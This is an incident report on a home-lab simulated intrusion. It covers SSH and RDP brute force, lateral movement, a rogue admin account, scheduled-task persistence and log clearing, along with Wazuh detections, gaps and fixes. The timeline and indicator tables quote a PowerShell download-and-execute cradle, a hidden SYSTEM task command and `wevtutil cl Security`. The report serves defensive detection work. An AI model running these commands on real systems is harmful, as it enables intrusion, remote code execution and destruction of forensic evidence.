# Incident Report, Multi-Stage Intrusion from LINUX-EP to WIN11

| Field | Value |
|---|---|
| Incident date | 2026-12-17 |
| Analyst | Kaleb Gordon |
| Severity | Critical: two hosts compromised, SYSTEM-level persistence, anti-forensics |
| Status | Closed. Lab exercise, all attacker artifacts removed |
| Affected hosts | LINUX-EP (192.168.64.4), WIN11 (192.168.64.3) |
| Initial source | 192.168.64.1 |
| MITRE ATT&CK | T1110.001 → T1078 → T1021.001 → T1136.001 / T1098 → T1059.001 / T1105 → T1053.005 → T1070.001 |

> Simulated intrusion run in my home lab (detections #5-#10). Steps on WIN11 after the RDP
> logon were executed with SYSTEM privileges to represent an attacker who has escalated.
> Every timestamp and rule ID below is from the Wazuh indexer.

## Summary
An external source brute-forced SSH on LINUX-EP and got in through a weak password within
17 seconds. From that server, the attacker brute-forced RDP on WIN11 and opened an
interactive desktop session. On WIN11 the attacker created a hidden local administrator,
ran a fileless PowerShell payload pulled from LINUX-EP, set up a scheduled task that runs
as SYSTEM at every logon, and finally cleared the Windows Security log. Every stage was
detected. The log clearing did not remove the evidence, because the events had already
been forwarded to the SIEM.

## Timeline (UTC)
| Time | Stage | Evidence (rule, level) | Host |
|---|---|---|---|
| 19:54:14 | SSH password guessing begins from 192.168.64.1 | 5760 ×18, L5 | LINUX-EP |
| 19:54:21 | Brute force recognized | 5763, L10 | LINUX-EP |
| 19:54:31 | Credential compromised: `Accepted password for victim` | 40112, L12 | LINUX-EP |
| 19:54:37 | Attacker logs in, runs discovery, `sudo -l` denied | 40112, L12, 5406, L5 | LINUX-EP |
| 20:08:25 | RDP password guessing from LINUX-EP → WIN11 | 60122 ×17, L5 (4625) | WIN11 |
| 20:08:33 | Brute force recognized | 60204, L10 | WIN11 |
| 20:08:48 | Credential compromised: `labuser` network logon | 92657, L6 (4624 type 3) | WIN11 |
| 20:09:05 | Lateral movement: interactive RDP session from 192.168.64.4 | 92653, L3 → custom 100100, L10 | WIN11 |
| 20:13:07 | Rogue account `hacker` created and added to Administrators | 60109, L8 (4720), 60154, L12 (4732) | WIN11 |
| 20:14:16 | Fileless payload: `IEX(New-Object Net.WebClient).DownloadString('http://192.168.64.4:8080/update.ps1')` | 91837, L4 (4104) → custom 100110, L12 | WIN11 |
| 20:14:18 | Payload served from the compromised server | Suricata 86601, SID 2034636 | LINUX-EP |
| 20:20:21 | Persistence: task `\UpdateCheck` runs `powershell -w hidden` as SYSTEM at logon | 60228, L4 (4698) → custom 100120, L12 | WIN11 |
| 20:24:07 | Anti-forensics: Security log cleared (3,902 → 9 records) | 63103, L5 (1102) → custom 100130 / 100131, L12 | WIN11 |

Custom rules 100100-100131 were written during the investigation to close gaps in the
built-in coverage (see Detection gaps). They were validated by replaying each technique.

## Indicators of compromise
| Type | Value | Context |
|---|---|---|
| IP | `192.168.64.1` | initial SSH brute force source |
| IP / host | `192.168.64.4` / `linux-ep` | pivot point: RDP brute force source and payload server |
| URL | `http://192.168.64.4:8080/update.ps1` | PowerShell payload |
| Account | `victim` (LINUX-EP), `labuser`, `hacker` (WIN11) | compromised / attacker-created |
| Scheduled task | `\UpdateCheck` → `powershell -w hidden -c …`, SYSTEM, at logon | persistence |
| Command | `wevtutil cl Security` | anti-forensics |

## Detection gaps found
| Stage | Built-in result | Problem | Fix |
|---|---|---|---|
| RDP interactive logon | 92653, L3 | High-risk lateral movement scored as informational | 100100, L10 (chained off 92653) |
| Download cradle | Sysmon event matched 92028, L0, so no alert | URL ending in `.ps1` made the cradle look like a normal script run | 100110, L12 (chained off 92027/92028/61603) |
| Scheduled task | 60228, L4 for every task | Malicious and benign tasks scored the same | 100120, L12 on interpreter + SYSTEM/hidden. Benign SYSTEM task tested, no false positive |
| Log clearing | 63103 at L5, `wevtutil` unalerted | Anti-forensics scored like one failed login | 100130 (1102) + 100131 (`wevtutil cl`, any log), L12 |
| Network | Suricata silent on the short SSH and internal RDP brute forces | Under the ET thresholds, and east-west traffic is mostly unmonitored | Host-log detections carried these stages |

## Root causes
1. SSH and RDP accepted passwords, and both accounts had guessable ones (`Password123!`).
2. No account lockout on WIN11, and no rate-limiting on SSH.
3. A server was allowed to reach a workstation over RDP (no east-west segmentation).
4. The built-in detection severity for post-compromise techniques was too low to surface
   them in a queue.

## Response performed
- Removed attacker artifacts: deleted `victim`, `labuser` and `hacker`, deleted task
  `\UpdateCheck`, and stopped the payload server on LINUX-EP.
- Restored hardening: RDP disabled and its firewall rule closed, account lockout
  threshold restored to 10.
- Deployed the five custom rules permanently to the SIEM.

## Recommendations
1. Key-only SSH, RDP only through a jump host with MFA, and lockout plus rate-limiting.
2. Block server → workstation RDP (east-west segmentation). Alert on any internal host
   RDPing to a workstation.
3. Keep script-block logging, Sysmon and central forwarding fleet-wide. They are what
   defeated the log wipe.
4. Review built-in rule levels for post-exploitation techniques, and test every detection
   against a real replay before relying on it.
